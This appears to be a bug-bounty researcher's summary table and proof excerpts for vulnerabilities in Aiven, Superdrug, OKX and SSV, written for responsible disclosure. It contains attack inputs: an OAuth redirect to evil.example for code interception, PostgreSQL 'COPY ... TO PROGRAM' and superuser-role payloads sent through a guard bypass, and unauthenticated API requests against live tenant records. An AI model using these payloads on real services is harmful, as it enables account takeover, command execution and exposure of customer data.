# Confirmed bugs — runnable PoCs and proof status

> One-command runner: `./run_all_pocs.sh` · per-bug commands: `POC_RUNBOOK.md` · latest results: `POC_RESULTS.md`

> **2026-11-23 correction:** see `aiven.io/ADDENDUM_2026-11-23.md`. The admin-api OAuth chain is OOS for Bugcrowd (`admin-api.aiven.io` is not listed); the MCP production role is `avnadmin` (no OS RCE/superuser, `COPY ... TO PROGRAM` blocked); new read-only dblink SSRF in `aiven.io/NEW_FINDINGS_2026-11-23.md`.

| # | Bug | Class / severity | PoC command | Output | Status |
|---:|---|---|---|---|---|
| 1 | **Aiven OAuth code interception** — public client secret + unvalidated `redirect_uri` | ATO chain / High 8.1 | `bash aiven.io/poc/oauth_chain_poc.sh --token-check` | `aiven.io/poc/oauth_chain_output.txt` | CONFIRMED components; victim Okta hop NOT EXECUTED |
| 2 | **Aiven MCP write-guard bypass → PostgreSQL RCE primitive** | RCE / High-Critical conditional | `bash aiven.io/poc/mcp_rce_poc.sh` | `aiven.io/poc/mcp_rce_output.txt` | Guard bypass + local Postgres command execution CONFIRMED; production role NOT EXECUTED |
| 3 | **Superdrug Video GP multi-tenant exposure** | Broken access control / Medium 5.3 | `bash superdrug.com/poc/videogp_poc.sh` | `superdrug.com/poc/videogp_output.txt` | CONFIRMED unauthenticated tenant registry + live schedule; no patient PII observed |
| 4 | **OKX Bitcoin BIP-322 Taproot bypass** | Auth bypass / Critical 9.1 | `go test -run TestBIP322_P2TR_IgnoresClaimedAddress -v` in `coins/bitcoin` | `okx.com/poc/bitcoin_bip322_p2tr_output.txt` | CONFIRMED; focused report `okx.com/H1_REPORTS/03_bitcoin_bip322_taproot_bypass.md` |
| 5 | **SSV partial-removal vUnits inflation** | Accounting / Critical accounting, known issue | `forge test --match-contract SSVPartialRemovalPoC -vv` | `ssv.network/POC/poc-output.txt` | CONFIRMED accounting; **Known Issues 6a/6e — do not submit** |

## Exact proof highlights

### 1) Aiven OAuth

```text
config: https://regatta.aiven.io/config.2026-11-19T13:00:21Z.gdec329e97359.js
client_id: lJXuUHUevuBUwhv8
client_secret: lJb2B3...(redacted) (public in SPA)
admin_api: https://admin-api.aiven.io:4343
HTTP/2 307
location: /v1/oauth/okta/authorize
post_login_redirect: ...redirect_uri=https%3A%2F%2Fevil.example%2Fcb...
CONFIRMED: attacker redirect_uri was accepted and persisted for post-login use.
Token endpoint (fake code): HTTP 400 {"error":"invalid_request"}
```

The remaining hop is an Aiven employee completing Okta; the admin code is then
delivered to the attacker redirect. Without that victim, this is a High
misconfiguration/interception primitive, not a completed admin ATO.

### 2) Aiven MCP → PostgreSQL RCE primitive

```text
d07c8eed0ad623cbe2c811384c32ef0e17a37253 (v1.21.0)
{"query":"COPY (SELECT 'pwn') TO PROGRAM 'id'","result":{"valid":true,"stmtType":"CopyStmt"}}
{"query":"CREATE ROLE attacker LOGIN SUPERUSER PASSWORD 'pwn'","result":{"valid":true,"stmtType":"CreateRoleStmt"}}
{"query":"ALTER ROLE attacker WITH SUPERUSER","result":{"valid":true,"stmtType":"AlterRoleStmt"}}
COPY 1
-rw-------    1 postgres postgres 0 ... /tmp/pwned_by_copy
CONFIRMED: COPY ... TO PROGRAM executed a shell command as the PostgreSQL OS user.
```

Production impact depends on the Aiven PG Editor role having
`pg_execute_server_program`/superuser or `CREATEROLE`; a valid Aiven token and
service are required and were not available.

### 3) Superdrug

```text
GET /api/v1/clients/3 -> 200, clientName "Axa"
GET /api/v1/clients/1263 -> 200, clientName "Superdrug"
GET /api/v1/clients/1263/appointmentsSummary -> 200, 251 rows, live slots
CONFIRMED: unauthenticated tenant + live schedule access
```

No patient PII observed; severity stays Medium 5.3.

## Reproduction notes

- All scripts are read-only except the Aiven token sanity check (fake code) and
  the local PostgreSQL container.
- No Aiven employee login, customer data, or production admin API call was made.
- No credentials/secrets were used; the Aiven client secret is already public in
  the SPA.
